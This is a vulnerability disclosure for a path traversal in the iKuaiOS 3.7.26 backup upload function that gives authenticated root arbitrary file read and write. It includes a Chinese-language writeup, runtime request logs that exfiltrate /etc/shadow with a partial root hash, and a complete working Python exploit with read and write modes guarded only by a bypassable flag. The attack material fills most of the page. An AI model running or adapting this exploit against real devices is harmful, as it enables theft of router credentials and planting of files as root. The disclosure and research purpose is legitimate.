# iKuaiOS 3.7.26 — backup upload path traversal, root arbitrary read/write (CAN-2026-2045957)

**MITRE CAN:** CAN-2026-2045957
**Evidence date:** 2026-12-10 (mirror)  
**Contact:** waterhunter2000@gmail.com

## Description (as submitted to MITRE)

iKuaiOS 3.7.26 Build202609111743: the backup FUNCAPI upload() only checks srcfile/dstfile for emptiness, then executes mv "$IK_DIR_IMPORT/$srcfile" "$IK_DIR_BAK/$dstfile" with no path validation. Both directions traverse: srcfile=../../../etc/shadow moves the shadow file into the backup dir and backup EXPORT + /Action/download serves it back (root arbitrary read — /etc/shadow exfiltrated at runtime, 212 bytes plaintext); dstfile=../../../tmp/... plants attacker-controlled content anywhere as root. Runtime three-state PoC. Vendor notified 2026-11-30.

---

## Finding writeup

```
# iKuai 3.7.26 Build202609111743 — backup upload() 路径遍历 → root 任意文件读/写/删（CWE-22）

**状态：运行时三态实证完成（2026-11-30 凌晨）→ 厂商通知 → MITRE CNA-LR**
**CVSS 3.1**: AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:N = 6.5（读配置库可致全凭据泄露；写可破坏配置/植入内容）
**前置条件**：admin 会话（post-auth；未登录所有 backup action 返 10014）

## 根因

`/usr/ikuai/function/backup`（bash FUNCAPI）`upload()`：

```bash
upload(){
	check_varl 'dstfile != "" and != "default"' 'srcfile != ""' || exit 1   ← 仅空值/default 检查
	if [ ! -f "$IK_DIR_IMPORT/$srcfile" ];then ...                           ← -f 判存在（遍历后仍成立）
	...
	mv "$IK_DIR_IMPORT/$srcfile" "$IK_DIR_BAK/$dstfile"                      ← 无路径校验
}
```

与 finding04（file_mgmt remove）同一系统性缺陷：**FUNCAPI 参数不做路径规范化/包含校验**；
框架黑名单不拦 `.`/`/`。

## 三原语（全部运行时实证）

| # | 原语 | 请求 | 证据 |
|---|---|---|---|
| 读 | srcfile 遍历 + EXPORT + download | upload{srcfile:../../../etc/shadow, dstfile:shadow_steal.bak} → EXPORT → GET /Action/download | **/etc/shadow 212B 明文回传**（root:$1$9.EU8ItY$...）|
| 写 | 上传受控 import 文件 + dstfile 遍历 mv | upload{srcfile:evil.txt, dstfile:../../../tmp/moved_pwn} | **/tmp/moved_pwn 内容=受控串** |
| 删 | 同函数限流分支 | rm -f "$IK_DIR_IMPORT/$srcfile" | 与 finding04 同类（代码在案） |

对照态：未登录 10014；EXPORT 对非 create 生成的文件**不加密直出**（tar+AES 只包 create 的配置备份）。

## 影响

- 读 `/etc/shadow`（root 哈希）→ 离线爆破
- 读 `/etc/mnt/ikuai/config.db`（全量配置：PPPoE/DDNS/上网行为/内网拓扑/用户凭据）
- 写：受控内容落任意可写路径（/tmp、/etc/log、/etc/mnt/*）→ 配置破坏、反取证擦除、持久化内容预置

## 查重

- CVE-2026-78799（笼统公告，≤3.7.23Ent/≤4.0.304Free）+ 28075（未授权下载）+ 40469（proxy SSRF）+ 34849（ActionLogin）均不撞本 sink。
- 本 finding（backup upload 的 srcfile/dstfile 遍历）与 finding04（file_mgmt remove 删除）= 不同 func/不同 sink/不同原语，独立成单。

## 文件

| 文件 | 说明 |
|---|---|
| `poc_ikuai_backup_trav.py` | read/write 双模式纯标准库 PoC（--authorized 守卫） |
| `evidence_20261129.txt` | S-A/S-B 原始请求响应 + shadow 内容 + 根因 + 查重 |
| `backup_from_guest.sh` | 从运行机取回的脚本原文 |
```

## Runtime PoC evidence

```
=== iKuai 3.7.26 Build202609111743 — backup upload() 路径遍历 任意文件读/写/删 (2026-11-30 凌晨) ===

[环境] ikuai_qemu 容器（正版 3.7.26 x64 镜像 QEMU 引导），admin 会话。

[S-A] srcfile 遍历 → 任意文件读（/etc/shadow 被窃）
POST /Action/call {"func_name":"backup","action":"upload",
  "param":{"srcfile":"../../../etc/shadow","dstfile":"shadow_steal.bak"}}
  -> {"Result":30000,"ErrMsg":"Success"}        （-f 判 /tmp/iktmp/import/../../etc/shadow 存在 ✓）
POST /Action/call {"func_name":"backup","action":"EXPORT","param":{"srcfile":"shadow_steal.bak"}}
  -> {"Result":30000,"ErrMsg":"Success","Filename":"shadow_steal.bak"}
GET  /Action/download?filename=shadow_steal.bak   （带 admin 会话）
  -> 200, 212 bytes, 内容 = "root:$1$9.EU8ItY$z4EfK4vQ.tIaWfa8OR6HS1:17857:0:99999:7:::..."
  ← root 哈希整个 /etc/shadow 明文回传 ✓（EXPORT 对非 create 生成的文件不加密直出）

[S-B] dstfile 遍历 → 任意文件写（受控内容落任意路径）
POST /Action/upload (multipart 字段名=evil.txt, 内容="PWNED-CONTENT-ROOT-WRITE-PROOF")  -> 10000
POST /Action/call {"func_name":"backup","action":"upload",
  "param":{"srcfile":"evil.txt","dstfile":"../../../tmp/moved_pwn"}}
  -> {"Result":30000,"ErrMsg":"Success"}
事后 shell: cat /tmp/moved_pwn -> "PWNED-CONTENT-ROOT-WRITE-PROOF"  ← 受控内容以 root 落到任意路径 ✓

[S0 对照] upload 无遍历 {srcfile:"normal.txt"} → 正常走 IMPORT→BAK 流程;
  未登录 → 10014 no login authentication（post-auth 确认）
[附带] rm -f "$IK_DIR_IMPORT/$srcfile"（同函数限流分支）同样可遍历删除。

[根因] /usr/ikuai/function/backup（bash FUNCAPI）:
  upload(){
    check_varl 'dstfile != "" and != "default"' 'srcfile != ""' || exit 1   ← 只查空/default
    if [ ! -f "$IK_DIR_IMPORT/$srcfile" ];then ...
    mv "$IK_DIR_IMPORT/$srcfile" "$IK_DIR_BAK/$dstfile" }                  ← 无路径校验
  框架黑名单不拦 . 与 / → ../../ 直达任意路径（与 finding04 同一系统性缺陷：FUNCAPI 参数零校验）。

[影响]
  读: /etc/shadow（root 哈希）、/etc/mnt/ikuai/config.db（全量配置含 PPPoE/DDNS/用户凭据）
  写: 受控内容覆盖任意可写路径（/tmp、/etc/log、/etc/mnt/* 等）→ 配置破坏/持久化后门
  删: 任意文件删除（rm -f 分支）

[查重] CVE-2026-78799（笼统无端点）+ 28075（下载）/40469（proxy SSRF）/34849（ActionLogin）均不撞
  本 sink（backup upload 的 srcfile/dstfile 遍历）。
```

## PoC script

```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iKuai (iKuai8) 3.7.26 Build202609111743 - Authenticated root arbitrary file read/write
=======================================================================================
func_name=backup, action=upload: "srcfile" and "dstfile" are only checked for
emptiness (and dstfile != "default") and then used as

    mv "$IK_DIR_IMPORT/$srcfile" "$IK_DIR_BAK/$dstfile"

with NO path validation.  Both directions traverse:

  * srcfile=../../../etc/shadow            -> shadow is MOVED into the backup dir,
     which backup EXPORT + GET /Action/download then serves back to the caller
     (plaintext arbitrary root file READ; /etc/shadow runtime-verified).
  * dstfile=../../../tmp/anywhere          -> a previously uploaded import file
     (attacker-controlled content) lands at ANY path as root (arbitrary WRITE;
     runtime-verified).

Precondition: an authenticated admin session (all backup actions return
10014 "no login authentication" otherwise).  The framework parameter blacklist
blocks $ ; | & ' " space \\n \\r backtick backslash but NOT "." or "/".

Stdlib only. Use only against devices you are authorized to test.
"""
import argparse
import hashlib
import http.cookiejar
import ipaddress
import json
import sys
import urllib.parse
import urllib.request


def is_private(host: str) -> bool:
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except ValueError:
        return host.endswith(".local")


def main():
    ap = argparse.ArgumentParser(description="iKuai 3.7.26 backup upload() traversal")
    ap.add_argument("--target", required=True, help="http://host[:port]")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--mode", choices=["read", "write"], default="read")
    ap.add_argument("--remote-src", default="../../../etc/shadow",
                    help="READ mode: file to steal (relative to /tmp/iktmp/import)")
    ap.add_argument("--store-name", default="shadow_steal.bak",
                    help="READ mode: name under the backup dir")
    ap.add_argument("--local-file", default=None,
                    help="WRITE mode: local file whose content to plant")
    ap.add_argument("--remote-dst", default="../../../tmp/moved_pwn",
                    help="WRITE mode: destination path on the device")
    ap.add_argument("--authorized", action="store_true")
    args = ap.parse_args()

    host = urllib.parse.urlparse(args.target).hostname or ""
    if not is_private(host) and not args.authorized:
        sys.exit("[!] target is not private/loopback; rerun with --authorized only if you "
                 "have explicit permission to test this host.")

    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

    def post_json(path: str, obj) -> bytes:
        req = urllib.request.Request(args.target.rstrip("/") + path,
                                     data=json.dumps(obj).encode(),
                                     headers={"Content-Type": "application/json"})
        return op.open(req, timeout=15).read()

    print("[1] login ->", post_json("/Action/login",
          {"username": args.user, "passwd": hashlib.md5(args.password.encode()).hexdigest(),
           "remember": False})[:60])

    if args.mode == "read":
        print("[2] upload(traversal src) ->", post_json("/Action/call", {
            "func_name": "backup", "action": "upload",
            "param": {"srcfile": args.remote_src, "dstfile": args.store_name}})[:80])
        print("[3] EXPORT ->", post_json("/Action/call", {
            "func_name": "backup", "action": "EXPORT",
            "param": {"srcfile": args.store_name}})[:100])
        r = op.open(urllib.request.Request(
            args.target.rstrip("/") + "/Action/download?filename=" + args.store_name), timeout=20)
        data = r.read()
        print("[4] download ->", r.status, len(data), "bytes")
        sys.stdout.write(data[:400].decode("utf-8", "replace"))
    else:
        if not args.local_file:
            sys.exit("[!] --local-file required for write mode")
        content = open(args.local_file, "rb").read()
        boundary = "----ikpocwrite"
        parts = [("--%s\r\n" % boundary).encode(),
                 ('Content-Disposition: form-data; name="plant.txt"; filename="plant.txt"\r\n\r\n').encode(),
                 content, ("\r\n--%s--\r\n" % boundary).encode()]
        body = b"".join(parts)
        req = urllib.request.Request(args.target.rstrip("/") + "/Action/upload", data=body,
                                     headers={"Content-Type": "multipart/form-data; boundary=" + boundary})
        print("[2] upload(import) ->", op.open(req, timeout=15).read()[:60])
        print("[3] upload(move traversal) ->", post_json("/Action/call", {
            "func_name": "backup", "action": "upload",
            "param": {"srcfile": "plant.txt", "dstfile": args.remote_dst}})[:80])
        print("[*] verify: %s on the device now contains the planted content." % args.remote_dst)


if __name__ == "__main__":
    main()
```
